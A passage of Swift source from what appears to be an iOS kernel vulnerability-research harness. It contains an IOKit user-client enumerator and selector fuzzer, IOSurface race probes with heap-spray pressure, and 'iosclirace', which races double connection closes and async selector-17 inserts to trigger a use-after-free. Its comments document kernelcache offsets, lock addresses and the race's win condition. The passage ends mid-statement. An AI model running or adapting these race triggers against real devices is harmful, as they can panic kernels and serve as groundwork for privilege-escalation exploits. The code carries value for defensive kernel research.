    // actually open from the uid-501 app with no entitlement. That set is the
    // real app-reachable user-client surface. With `sweep`, each openable class
    // is re-opened by name and its selectors are probed with `fuzzsvc`'s shape
    // set, so *responsive* selectors (not just openable clients) are visible.
    private func cmdIOSCensus(args: [String]) -> String {
        let sweep = args.contains("sweep")
        let budget = Double(args.first(where: { Double($0) != nil }) ?? "20") ?? 20
        let deadline = Date().addingTimeInterval(budget)
        var lines = ["ioscensus: walk all IOService instances; IOServiceOpen t0..t7"
                     + (sweep ? "; then sweep openable selectors" : "")]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else {
            return "ioscensus: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGetSvc = dlsym(kit, "IOServiceGetMatchingService"),
              let fGetSvcs = dlsym(kit, "IOServiceGetMatchingServices"),
              let fIterNext = dlsym(kit, "IOIteratorNext"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fRelease = dlsym(kit, "IOObjectRelease"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "ioscensus: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGetSvc = unsafeBitCast(fGetSvc, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioGetSvcs = unsafeBitCast(fGetSvcs, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?,
                             UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioIterNext = unsafeBitCast(fIterNext, to:
            (@convention(c) (UInt32) -> UInt32).self)
        // kern_return_t IOObjectGetClass(io_object_t, io_name_t /* char[128] */)
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let ioRelease = unsafeBitCast(fRelease, to:
            (@convention(c) (UInt32) -> Int32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOService") else {
            return "ioscensus: IOServiceMatching failed\n"
        }
        var iter: UInt32 = 0
        let kr = ioGetSvcs(0, dict as UnsafeMutableRawPointer?, &iter)
        guard kr == 0, iter != 0 else {
            return "ioscensus: IOServiceGetMatchingServices kr=0x"
                + String(UInt32(bitPattern: kr), radix: 16) + "\n"
        }
        defer { _ = ioRelease(iter) }

        var total = 0
        var seen = Set<String>()
        var openable: [(String, UInt32)] = []
        var namebuf = [CChar](repeating: 0, count: 128)
        // Snapshot first, open later. `IOServiceOpen` publishes a user-client
        // object into the IOService plane; doing that (and the matching
        // `IOObjectRelease`) while the `IOServiceGetMatchingServices` iterator
        // is still descending mutates the registry mid-walk and truncates the
        // iteration. That truncation is deterministic, not budget-driven: a
        // 120 s budget still stopped at the same 1081 instances as a 20 s one.
        // Collect the owned object ports, finish iterating, then open/release
        // each snapshotted port.
        var ports: [UInt32] = []
        var obj = ioIterNext(iter)
        while obj != 0 {
            ports.append(obj)
            if ports.count > 8192 || Date() > deadline { break }
            obj = ioIterNext(iter)
        }
        total = ports.count
        for obj in ports {
            namebuf.withUnsafeMutableBufferPointer { bp in
                _ = ioGetClass(obj, bp.baseAddress)
            }
            let cls = String(cString: namebuf)
            for t: UInt32 in 0...7 {
                let key = "\(cls)#\(t)"
                if seen.contains(key) { continue }
                var conn: UInt32 = 0
                if ioOpen(obj, task, t, &conn) == 0 && conn != 0 {
                    _ = ioClose(conn)
                    seen.insert(key)
                    openable.append((cls, t))
                }
            }
            _ = ioRelease(obj)
        }
        lines.append("  scanned \(total) IOService instances")
        lines.append("  openable (class,type) pairs: \(openable.count)")
        var byClass: [String: [UInt32]] = [:]
        for (c, t) in openable { byClass[c, default: []].append(t) }
        let classNames = byClass.keys.sorted()
        for c in classNames {
            lines.append("    \(c)  open types: "
                + byClass[c]!.sorted { $0 < $1 }.map(String.init).joined(separator: ","))
        }

        if sweep {
            let shapes: [(Int, Int)] = [(0, 0), (1, 0), (2, 0), (4, 0),
                                        (0, 8), (0, 16), (0, 24), (0, 64)]
            lines.append("  --- selector sweep on \(classNames.count) openable class(es) ---")
            var calls = 0
            for c in classNames {
                guard Date() < deadline else { lines.append("    (budget hit)"); break }
                guard let d2 = ioMatch(c) else {
                    lines.append("    \(c): rematch failed"); continue
                }
                let svc = ioGetSvc(0, d2 as UnsafeMutableRawPointer?)
                if svc == 0 { lines.append("    \(c): not present on rematch"); continue }
                var conn: UInt32 = 0
                guard ioOpen(svc, task, byClass[c]!.first ?? 0, &conn) == 0, conn != 0 else {
                    lines.append("    \(c): reopen failed"); continue
                }
                var hits: [(Int, Int, Int, UInt32)] = []
                outer: for sel in 0..<48 {
                    for (si, st) in shapes {
                        if Date() > deadline { break outer }
                        var input = [UInt64](repeating: 0, count: max(si, 1))
                        var sIn = [UInt8](repeating: 0, count: max(st, 1))
                        var sOut = [UInt8](repeating: 0, count: 64)
                        var out = [UInt64](repeating: 0, count: 1)
                        var soCnt: UInt32 = 0
                        var stoCnt = 0
                        let k = sIn.withUnsafeBytes { src -> Int32 in
                            sOut.withUnsafeMutableBytes { dst -> Int32 in
                                call(conn, UInt32(sel), input, UInt32(si),
                                     src.baseAddress!, st, &out, &soCnt,
                                     dst.baseAddress!, &stoCnt)
                            }
                        }
                        calls += 1
                        let code = UInt32(bitPattern: k)
                        if code != 0xe00002c2 { hits.append((sel, si, st, code)) }
                    }
                }
                _ = ioClose(conn)
                lines.append("    \(c): \(hits.count) non-BadArgument")
                for (sel, si, st, code) in hits.prefix(20) {
                    lines.append(String(format: "       sel %-3d si=%-2d st=%-3d -> 0x%08x",
                                        sel, si, st, code))
                }
            }
            lines.append("  total sweep calls: \(calls)")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdMetalFuzz(args: [String]) -> String {
        let n = max(Int(args.first ?? "2000") ?? 2000, 1)
        return MetalFuzz.run(iterations: n).joined(separator: "\n") + "\n"
    }

    // MARK: - iosrace (public-API race on the IOSurface lookup/teardown path)
    //
    // Why this and not more selector fuzzing. The 27.2 fix adds a not-ready gate
    // to a keyed list lookup and marks nodes not-ready during teardown; in 27.0.1
    // nothing stops a lookup from handing out a node that is being destroyed.
    // Both sides are reachable through the PUBLIC IOSurface API, which is
    // sanctioned, unentitled, and does not depend on any dispatch table being
    // decoded — so this exercises the same kernel code the fix protects.
    //
    // Shape: creator threads churn IOSurfaces (create → drop, so each iteration
    // destroys one), while lookup threads hammer IOSurfaceLookup on the most
    // recently published ID. A hit is a panic or corruption on a dev unit.
    private func cmdIOSRace(args: [String]) -> String {
        let workers = max(Int(args.first ?? "4") ?? 4, 2)
        let seconds = Double(args.dropFirst().first ?? "6") ?? 6
        var lines = ["iosrace: \(workers) workers for \(seconds)s "
                     + "(IOSurfaceCreate/drop vs IOSurfaceLookup)"]
        let deadline = Date().addingTimeInterval(seconds)
        let lock = NSLock()
        var published: UInt32 = 0
        var created = 0
        var looked = 0
        var lookMiss = 0
        let props: [CFString: Any] = [
            kIOSurfaceWidth: 128,
            kIOSurfaceHeight: 128,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241,   // 'BGRA'
        ]

        DispatchQueue.concurrentPerform(iterations: workers) { i in
            var localCreated = 0, localLooked = 0, localMiss = 0
            let isLookup = (i % 2 == 1)
            while Date() < deadline {
                if isLookup {
                    lock.lock(); let id = published; lock.unlock()
                    if id != 0 {
                        localLooked += 1
                        if IOSurfaceLookup(id) == nil { localMiss += 1 }
                    }
                } else {
                    // Create and immediately drop: ARC releases at scope exit,
                    // which is what drives the teardown path.
                    if let surf = IOSurfaceCreate(props as CFDictionary) {
                        let id = IOSurfaceGetID(surf)
                        lock.lock(); published = id; lock.unlock()
                        localCreated += 1
                        _ = IOSurfaceGetBaseAddress(surf)
                    }
                }
            }
            lock.lock()
            created += localCreated; looked += localLooked; lookMiss += localMiss
            lock.unlock()
        }
        lines.append("  created+dropped: \(created)")
        lines.append("  lookups: \(looked)  (misses \(lookMiss) — misses are expected"
                     + " once a surface is torn down)")
        lines.append("  survived: no panic. The race did not fire in this window;")
        lines.append("  it proves nothing either way, and is safe to repeat.")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Direct IOSurface notification-client lifetime probe based on the
    /// external iOS 27 research arm. This keeps the stale surface ID live
    /// while the surface is released, races the private set/remove calls, and
    /// applies bounded surface spray pressure. It records return codes and
    /// process survival; it does not claim a privilege transition by itself.
    private func cmdIOSNotify(args: [String]) -> String {
        func num(_ key: String, _ def: Int) -> Int {
            for a in args where a.hasPrefix(key + "=") {
                return Int(a.dropFirst(key.count + 1)) ?? def
            }
            return def
        }
        let rounds = min(max(num("rounds", 64), 1), 256)
        let sprayCount = min(max(num("spray", 48), 1), 128)
        let workers = min(max(num("workers", 2), 0), 4)
        let sprayNotify = args.contains("spraynotify")
        var lines = ["iosnotify: private IOSurface notify probe rounds=\(rounds) spray=\(sprayCount) workers=\(workers) spraynotify=\(sprayNotify ? 1 : 0) uid=\(getuid())"]

        guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW),
              let setSym = dlsym(fwk, "IOSurfaceClientSetSurfaceNotify"),
              let removeSym = dlsym(fwk, "IOSurfaceClientRemoveSurfaceNotify") else {
            return lines.joined(separator: "\n") + "\n  private notify symbols unavailable\n"
        }
        defer { dlclose(fwk) }
        typealias SetNotify = @convention(c) (mach_port_t, UInt64, UInt64) -> Int32
        typealias RemoveNotify = @convention(c) (UInt64) -> Int32
        let setNotify = unsafeBitCast(setSym, to: SetNotify.self)
        let removeNotify = unsafeBitCast(removeSym, to: RemoveNotify.self)

        var port: mach_port_t = 0
        let pkr = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &port)
        guard pkr == KERN_SUCCESS, port != 0 else {
            return lines.joined(separator: "\n") + String(format: "\n  mach port allocation failed 0x%08x\n", pkr)
        }
        defer { mach_port_destroy(mach_task_self_, port) }

        let props: [CFString: Any] = [
            kIOSurfaceWidth: 256,
            kIOSurfaceHeight: 256,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241
        ]
        func makeSurface() -> IOSurfaceRef? { IOSurfaceCreate(props as CFDictionary) }

        var setOK = 0, setErr = 0, removeOK = 0, removeErr = 0
        var staleSet = 0, staleRemove = 0, reused = 0
        for round in 0..<rounds {
            var stale: IOSurfaceRef? = makeSurface()
            guard let live = stale else { lines.append("  round=\(round) create failed"); break }
            let sid = UInt64(IOSurfaceGetID(live))
            let first = setNotify(port, 1, sid)
            if first == 0 { setOK += 1 } else { setErr += 1 }

            let stop = UnsafeMutablePointer<UInt8>.allocate(capacity: 1)
            stop.pointee = 0
            let group = DispatchGroup()
            for _ in 0..<workers {
                group.enter()
                DispatchQueue.global(qos: .userInitiated).async {
                    while stop.pointee == 0 {
                        _ = setNotify(port, 1, sid)
                        _ = removeNotify(sid)
                    }
                    group.leave()
                }
            }

            // Keep the ID registered while ARC releases the surface object.
            stale = nil
            var spray: [IOSurfaceRef] = []
            spray.reserveCapacity(sprayCount)
            for _ in 0..<sprayCount {
                if let s = makeSurface() { spray.append(s) }
            }
            if sprayNotify {
                var spraySetOK = 0
                for s in spray {
                    let sprayID = UInt64(IOSurfaceGetID(s))
                    if setNotify(port, 1, sprayID) == 0 { spraySetOK += 1 }
                }
                if round % 16 == 0 {
                    lines.append("  round=\(round) same-path notification spray=\(spraySetOK)/\(spray.count)")
                }
            }
            stop.pointee = 1
            group.wait()
            stop.deallocate()

            let sr = setNotify(port, 1, sid)
            let rr = removeNotify(sid)
            if sr == 0 { staleSet += 1; setOK += 1 } else { setErr += 1 }
            if rr == 0 { staleRemove += 1; removeOK += 1 } else { removeErr += 1 }
            if let replacement = makeSurface(), UInt64(IOSurfaceGetID(replacement)) == sid { reused += 1 }
            if round % 16 == 0 {
                lines.append(String(format: "  round=%d sid=0x%llx first=0x%08x stale-set=0x%08x stale-remove=0x%08x",
                                    round, sid, UInt32(bitPattern: first), UInt32(bitPattern: sr), UInt32(bitPattern: rr)))
            }
            _ = spray.count
        }
        lines.append("  set ok=\(setOK) err=\(setErr) remove ok=\(removeOK) err=\(removeErr)")
        lines.append("  stale set-success=\(staleSet) stale remove-success=\(staleRemove) id-reuse=\(reused)")
        lines.append("  completed without an observed process fault; uid=\(getuid())")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Observe whether a selector-17 async registration still delivers a
    /// notification after its client connection has been closed. This is a
    /// narrow stale-node oracle for the 24A446 lifecycle finding: it records
    /// only the IOKit return code, close result, surface activity, and Mach
    /// message IDs. A message received after the close call returns may have
    /// been queued immediately before close, so it is never called a confirmed
    /// stale notification here. It does not dereference returned data as a
    /// kernel pointer, attempt an address/value write, or run a concurrent race.
    ///
    /// `ios17observe [surfaces=N] [wait=MS]`
    private func cmdIOS17Observe(args: [String]) -> String {
        func number(_ key: String, _ fallback: Int) -> Int {
            for arg in args where arg.hasPrefix(key + "=") {
                return Int(arg.dropFirst(key.count + 1)) ?? fallback
            }
            return fallback
        }
        let surfaceCount = min(max(number("surfaces", 64), 0), 256)
        let waitMs = min(max(number("wait", 100), 0), 1000)
        var lines = ["ios17observe: surfaces=\(surfaceCount) wait=\(waitMs)ms uid=\(getuid())"]

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return lines.joined(separator: "\n") + "\n  dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fRelease = dlsym(kit, "IOObjectRelease"),
              let fAsync = dlsym(kit, "IOConnectCallAsyncMethod") else {
            return lines.joined(separator: "\n") + "\n  required IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let ioRelease = unsafeBitCast(fRelease, to: (@convention(c) (UInt32) -> Int32).self)
        typealias AsyncFn = @convention(c) (UInt32, UInt32, UInt32,
                                            UnsafeMutablePointer<UInt64>?, UInt32,
                                            UnsafePointer<UInt64>?, UInt32,
                                            UnsafeRawPointer?, Int,
                                            UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                            UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let callAsync = unsafeBitCast(fAsync, to: AsyncFn.self)

        var wake: mach_port_t = 0
        let allocKr = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
        guard allocKr == KERN_SUCCESS, wake != 0 else {
            return lines.joined(separator: "\n") + String(format: "\n  mach port allocate failed 0x%08x\n", allocKr)
        }
        defer { _ = mach_port_destroy(mach_task_self_, wake) }
        let insertKr = mach_port_insert_right(mach_task_self_, wake, wake,
                                               mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
        guard insertKr == KERN_SUCCESS else {
            return lines.joined(separator: "\n") + String(format: "\n  mach send right failed 0x%08x\n", insertKr)
        }

        guard let dict = ioMatch("IOSurfaceRoot") else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot matching failed\n"
        }
        let service = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard service != 0 else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot not present\n"
        }
        defer { _ = ioRelease(service) }
        var conn: UInt32 = 0
        let openKr = ioOpen(service, mach_task_self_, 0, &conn)
        guard openKr == KERN_SUCCESS, conn != 0 else {
            return lines.joined(separator: "\n") + String(format: "\n  open failed 0x%08x\n", UInt32(bitPattern: openKr))
        }

        var input = [UInt64](repeating: 0, count: 3)
        input[1] = UInt64(Date().timeIntervalSince1970.bitPattern) ^ 0x5350_4259_3137_0001
        input[2] = input[1] ^ 0x8000_0000_0000_0000
        var refs: [UInt64] = [input[2]]
        let callKr: Int32 = input.withUnsafeBufferPointer { values in
            refs.withUnsafeMutableBufferPointer { reference in
                callAsync(conn, 17, wake, reference.baseAddress, 1,
                          nil, 0, values.baseAddress, 24,
                          nil, nil, nil, nil)
            }
        }
        let closeKr = ioClose(conn)
        lines.append(String(format: "  selector17 async=0x%08x close=0x%08x",
                            UInt32(bitPattern: callKr), UInt32(bitPattern: closeKr)))

        let props: [CFString: Any] = [
            kIOSurfaceWidth: 64,
            kIOSurfaceHeight: 64,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241
        ]
        var created = 0
        for _ in 0..<surfaceCount {
            if let surface = IOSurfaceCreate(props as CFDictionary) {
                created += 1
                _ = IOSurfaceGetID(surface)
            }
        }

        var messages = 0
        var ids: [String] = []
        let timeout = mach_msg_timeout_t(waitMs)
        for _ in 0..<8 {
            var buffer = [UInt8](repeating: 0, count: 0x1000)
            let receiveKr: kern_return_t = buffer.withUnsafeMutableBytes { raw in
                guard let header = raw.baseAddress?.assumingMemoryBound(to: mach_msg_header_t.self) else {
                    return KERN_INVALID_ADDRESS
                }
                header.pointee.msgh_size = mach_msg_size_t(raw.count)
                header.pointee.msgh_local_port = wake
                header.pointee.msgh_bits = 0
                return mach_msg(header,
                                mach_msg_option_t(MACH_RCV_MSG) | mach_msg_option_t(MACH_RCV_TIMEOUT),
                                0, mach_msg_size_t(raw.count), wake, timeout, 0)
            }
            guard receiveKr == KERN_SUCCESS else { break }
            messages += 1
            let msgID = buffer.withUnsafeBytes {
                $0.loadUnaligned(fromByteOffset: 20, as: UInt32.self)
            }
            ids.append(String(format: "0x%08x", msgID))
        }
        lines.append("  surfaces created+dropped=\(created) post-close messages=\(messages)")
        if !ids.isEmpty { lines.append("  message IDs: " + ids.joined(separator: " ")) }
        let callOK = callKr == KERN_SUCCESS
        let closeOK = closeKr == KERN_SUCCESS
        if !callOK {
            lines.append("  oracle: NOT_REACHED (selector17 async registration failed; no vulnerability conclusion)")
        } else if !closeOK {
            lines.append("  oracle: INCONCLUSIVE (connection close failed; lifecycle state is unknown)")
        } else if messages > 0 {
            lines.append("  oracle: ASYNC_MESSAGE_AFTER_CLOSE_RETURN (timing ambiguous; not a stale-node proof)")
        } else {
            lines.append("  oracle: INCONCLUSIVE_NO_POST_CLOSE_MESSAGE (bounded wait is not a negative)")
        }
        lines.append("  no kernel address/value interpretation performed")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - iosclirace (user-client lifecycle churn on IOSurfaceRoot)
    //
    // Why. STATUS 115: IOSurfaceRootUserClient's teardown virtual (vtable
    // slot 87; 0x9c613ac in the 24A446 kernelcache) performs three
    // independently-locked removals whose ORDER changed in 27.2 —
    //   24A446: array-remove (lock recv+0x3e8) → cookie sweep at [+0x170]
    //           (lock recv+0x140) → dl-list unlink (lock recv+0x150), with
    //           the deny-gate [this+0xf0] cleared only AFTER all three;
    //   24B119: unlink → array-remove → sweep, gate cleared FIRST, plus a
    //           new detached marker [this+0xf1].
    // Every IOServiceOpen + IOServiceClose pair on "IOSurfaceRoot" (type 0)
    // runs this teardown exactly once, so churning lifecycles puts fresh
    // teardown runs in flight while the surface create/drop + lookup storm
    // drives traffic through the same registries. With `double`, each cycle
    // ALSO fires two racing IOServiceClose calls on the SAME connection:
    // under 24A446's late gate-clear, both teardowns can pass the [+0xf0]
    // check and both run op A, whose not-found → panic is the designed
    // failure marker.
    //
    // Safety: bounded by the seconds argument (default 5, hard cap 60);
    // public IOKit lifecycle calls only; the measured failure event is a
    // kernel panic, which reboots the dev unit — the reboot IS the
    // measurement, and the churn itself touches nothing persistent.
    private func cmdIOSCliRace(args: [String]) -> String {
        func num(_ key: String, _ def: Int) -> Int {
            for a in args where a.hasPrefix(key + "=") {
                if let v = Int(a.dropFirst(key.count + 1)) { return v }
            }
            return def
        }
        let churners   = max(num("churn", 2), 1)
        let stormers   = max(num("storm", 4), 0)
        let seconds    = min(max(Double(num("secs", 5)), 1), 60)
        let doubleClose = args.contains("double")
        let sel17 = min(max(num("sel17", 0), 0), 4096)
        var lines = ["iosclirace: \(churners) churner(s), \(stormers) stormer(s), "
                     + String(format: "%.0f", seconds) + "s"
                     + (doubleClose ? ", double-close mode" : "")
                     + (sel17 > 0 ? ", sel17=\(sel17) insert storm" : "")]
        let deadline = Date().addingTimeInterval(seconds)
        let lock = NSLock()
        var published: UInt32 = 0
        var churns = 0, openErrs = 0, dblCycles = 0, dblOkCloses = 0
        var created = 0, looked = 0, lookMiss = 0
        var insOk = 0, insDup = 0, insErr = 0, insCalls = 0
        var insBadArg = 0, insNotReady = 0, insNotOpen = 0, insOther = 0
        var otherCodeHistogram = [UInt32: Int]()

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return lines.joined(separator: "\n") + "\n  iosclirace: dlopen IOKit failed\n"
        }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return lines.joined(separator: "\n") + "\n  iosclirace: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

        typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                         UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let asyncCall: AMFn? = dlsym(kit, "IOConnectCallAsyncMethod")
            .map { unsafeBitCast($0, to: AMFn.self) }

        // Fire one async sel-17 registration on `conn`. The gate keys on
        // structIn[1] paired with the client pointer and it requires the
        // asyncReference (args+0x10) to be non-null, so this MUST be async.
        // A unique key keeps each call on the insert path; the duplicate code
        // 0xe00002c9 is counted separately.
        //
        // `wake` is a caller-owned port that is REUSED across calls. The first
        // version allocated a fresh receive port per call, which leaked one
        // port name each time and tripped the 131072 per-process port limit
        // (ExcResource / PORT_SPACE -> SIGKILL). That kill was a harness
        // artifact, not the bug: no panic log accompanies it and the client is
        // reaped by the OS while the device stays up. Every async op may share
        // one wake port; its message queue is bounded by the kernel, so reuse
        // is both leak-free and memory-safe.
        func sel17Insert(_ conn: UInt32, _ key: UInt64, _ ref: UInt64, _ wake: UInt32) -> Int32 {
            guard let asyncCall else { return -1 }
            var refs: [UInt64] = [ref]
            var stu = [UInt64](repeating: 0, count: 3)
            stu[1] = key
            var rc: Int32 = -1
            stu.withUnsafeBytes { src in
                rc = asyncCall(conn, 17, wake, &refs, 1, nil, 0,
                               src.baseAddress!, 24, nil, nil, nil, nil)
            }
            return rc
        }

        guard let dict = ioMatch("IOSurfaceRoot") else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot matching failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard svc != 0 else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot not found\n"
        }

        let props: [CFString: Any] = [
            kIOSurfaceWidth: 128,
            kIOSurfaceHeight: 128,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241,   // 'BGRA'
        ]

        // One racing double close on `conn`: two threads released together,
        // joined before the next cycle so connection handles cannot leak.
        func doubleRacingClose(_ conn: UInt32) {
            let start = DispatchSemaphore(value: 0)
            let done = DispatchGroup()
            for _ in 0..<2 {
                done.enter()
                DispatchQueue.global().async {
                    _ = start.wait()
                    let r = ioClose(conn)
                    if r == 0 {
                        lock.lock(); dblOkCloses += 1; lock.unlock()
                    }
                    done.leave()
                }
            }
            lock.lock(); dblCycles += 1; lock.unlock()
            start.signal(); start.signal()
            done.wait()
        }

        DispatchQueue.concurrentPerform(iterations: churners + stormers) { i in
            if i < churners {
                // One reusable wake port per churner for the whole campaign.
                var wake: UInt32 = 0
                if sel17 > 0 {
                    _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
                }
                var cycle = 0
                while Date() < deadline {
                    cycle += 1
                    var conn: UInt32 = 0
                    if ioOpen(svc, task, 0, &conn) != 0 || conn == 0 {
                        lock.lock(); openErrs += 1; lock.unlock()
                        usleep(200); continue
                    }
                    if sel17 > 0 {
                        // Hammer sel-17 registrations on `conn` in a dedicated
                        // thread while the main path tears the connection down.
                        // The registration (gate 0x9c5c1c0) and the teardown
                        // sweep (helper3 0x9c5c434) both take the ctx+0x150
                        // lock, so the win condition is a registration whose
                        // gate acquires the lock AFTER the sweep releases it but
                        // BEFORE the client is freed. 24A446 has no
                        // [client+0xf1] not-ready guard, so nothing refuses that
                        // late registration; the stale (key,freed-uc) node
                        // survives in the shared ctx list at ctx+0x188 and the
                        // next surface op (notify-all-walk -> consume-B ->
                        // worker 0x9c66018) dereferences the freed client at
                        // [client+0xd8] / [client+0x108].
                        let stop = UnsafeMutablePointer<Bool>.allocate(capacity: 1)
                        stop.pointee = false
                        let base = UInt64(bitPattern: Int64(i)) &* 0x1000000
                                 &+ UInt64(bitPattern: Int64(cycle)) &* 0x10000
                        let grp = DispatchGroup()
                        grp.enter()
                        DispatchQueue.global().async {
                            var ok = 0, dup = 0, err = 0, calls = 0
                            var badArg = 0, notReady = 0, notOpen = 0, other = 0
                            var localOtherCodes = [UInt32: Int]()
                            while !stop.pointee {
                                let key = base &+ UInt64(calls) &+ 1
                                calls += 1
                                let rc = sel17Insert(conn, key,
                                                     key | 0x8000_0000_0000_0000, wake)
                                switch UInt32(bitPattern: rc) {
                                case 0x00000000: ok += 1
                                case 0xe00002c9: dup += 1
                                case 0xe00002c2: badArg += 1; err += 1
                                case 0xe00002d8: notReady += 1; err += 1
                                case 0xe00002bc: notOpen += 1; err += 1
                                default:
                                    other += 1
                                    err += 1
                                    let code = UInt32(bitPattern: rc)
                                    localOtherCodes[code, default: 0] += 1
                                }
                            }
                            lock.lock()
                            insOk += ok; insDup += dup; insErr += err
                            insCalls += calls
                            insBadArg += badArg; insNotReady += notReady
                            insNotOpen += notOpen; insOther += other
                            for (code, count) in localOtherCodes {
                                otherCodeHistogram[code, default: 0] += count
                            }
                            lock.unlock()
                            grp.leave()
                        }
                        // `delay` (µs) sweeps where the close lands relative to
                        // the start of the insert hammer; the race window is
                        // entered once the sweep has run.
                        let delay = min(max(num("delay", 1), 0), 20000)
                        if delay > 0 { usleep(UInt32(delay)) }
                        if doubleClose {
                            doubleRacingClose(conn)
                        } else {
                            _ = ioClose(conn)  // teardown races the hammer
                        }
                        stop.pointee = true
                        _ = grp.wait(timeout: .now() + 2)
                        stop.deallocate()
                    } else if doubleClose {
                        doubleRacingClose(conn)
                    } else {
                        _ = ioClose(conn)
                    }
                    lock.lock(); churns += 1; lock.unlock()
                }
                if wake != 0 { mach_port_deallocate(mach_task_self_, wake) }
            } else {
                // Surface storm, split create/drop vs lookup like iosrace.
                var localCreated = 0, localLooked = 0, localMiss = 0
                let isLookup = ((i - churners) % 2 == 1)
                while Date() < deadline {
                    if isLookup {
                        lock.lock(); let id = published; lock.unlock()
                        if id != 0 {
                            localLooked += 1
                            if IOSurfaceLookup(id) == nil { localMiss += 1 }
                        }
                    } else {
                        if let surf = IOSurfaceCreate(props as CFDictionary) {
                            let id = IOSurfaceGetID(surf)
                            lock.lock(); published = id; lock.unlock()
                            localCreated += 1
                            _ = IOSurfaceGetBaseAddress(surf)
                        }
                    }
                }
                lock.lock()
                created += localCreated; looked += localLooked; lookMiss += localMiss
                lock.unlock()
            }
        }

        lines.append("  churn open/close cycles: \(churns)  (IOServiceOpen errors \(openErrs))")
        lines.append("  racing double-close cycles: \(dblCycles), successful closes: \(dblOkCloses)"
                     + "  (> churns ⇒ both closes took the same client)")
        if sel17 > 0 {
            lines.append("  sel17 async inserts: \(insCalls) calls,"
